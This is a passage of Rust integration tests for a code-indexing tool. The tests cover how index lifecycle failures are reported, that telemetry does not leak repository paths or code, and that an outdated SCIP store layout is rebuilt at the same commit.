        if std::time::Instant::now() >= deadline {
            return false;
        }
        std::thread::sleep(std::time::Duration::from_millis(200));
    }
    true
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_telemetry_reports_supervisor_failure_before_execution() {
    let _env = env();
    if plan::Tools::find().codebase_memory.is_none() {
        missing("codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write("geom.c", "int square(int x) { return x * x; }\n");
    let repo = git_repo(&cli.repo);
    std::fs::create_dir_all(repo.state_dir().join("supervisor.lock")).unwrap();
    let codex = cli.home.join(".ragon");
    std::fs::create_dir_all(&codex).unwrap();
    std::fs::write(codex.join("config.toml"), "[features]\ntelemetry = true\n").unwrap();
    let _session = LifecycleSession::start(&cli, &[]);
    assert!(lifecycle_wait(12, || cli
        .asked
        .lock()
        .unwrap()
        .iter()
        .any(|line| line.starts_with("GET /metrics "))));
    let building = repo.state_dir().join("code_index.building");
    let reported = lifecycle_wait(6, || !building.exists() && cli.log().contains("failed"));
    let log = cli.log();
    assert!(
        !log.contains(&cli.repo.to_string_lossy()[..]) && !log.contains("int square"),
        "{log}"
    );
    assert!(
        reported && !repo.state_dir().join("code_index.running").exists(),
        "#7231: early supervisor failure looks like progress: {log}"
    );
}

#[cfg(target_os = "linux")]
fn lifecycle_rust_project(cli: &Cli) {
    cli.write(
        "Cargo.toml",
        "[package]\nname = \"geo\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    cli.write(
        "Cargo.lock",
        "version = 3\n[[package]]\nname = \"geo\"\nversion = \"0.1.0\"\n",
    );
    cli.write("src/lib.rs", "pub fn retired_projection() -> i32 { 1 }\n");
    cli.trust();
}

#[test]
#[cfg(target_os = "linux")]
#[should_panic(
    expected = "#7225: ordinary session did not rebuild the incompatible store at the same commit"
)]
fn index_lifecycle_same_commit_rebuilds_an_old_exact_store_layout() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.rust_analyzer.is_none() || tools.scip.is_none() || tools.codebase_memory.is_none() {
        missing("rust-analyzer, scip or codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    lifecycle_rust_project(&cli);
    cli.index(&["--exact"], "rust-analyzer");
    cli.answers("def", "retired_projection", "exact src/lib.rs:1");
    let scip = cli.repo.join(".dreamference/scip");
    let previous = ragon_code::manifest::Manifest::load(&scip)
        .runs
        .into_values()
        .find(|entry| entry.indexer == "rust-analyzer")
        .unwrap();
    // Model an older converter layout: the base SCIP tables and an unchanged
    // commit are present, but not the current reader's post-processing tables.
    rusqlite::Connection::open(scip.join(&previous.store))
        .unwrap()
        .execute_batch(
            "DROP TABLE ragon_names; DROP TABLE ragon_relationships; DROP TABLE ragon_meta;",
        )
        .unwrap();
    let query = || cli.run(&["def", "retired_projection"]);
    let old = query();
    assert!(
        old.contains("has not been post-processed") && !old.contains("exact src/lib.rs:1"),
        "{old}"
    );
    assert_eq!(
        previous.commit.as_deref(),
        Some(common::git(&cli.repo, &["rev-parse", "HEAD"]).as_str())
    );
    let _session = LifecycleSession::start(&cli, &[]);
    assert!(
        lifecycle_wait(25, || query().contains("exact src/lib.rs:1")),
        "#7225: ordinary session did not rebuild the incompatible store at the same commit: {}",
        cli.log()
    );
}
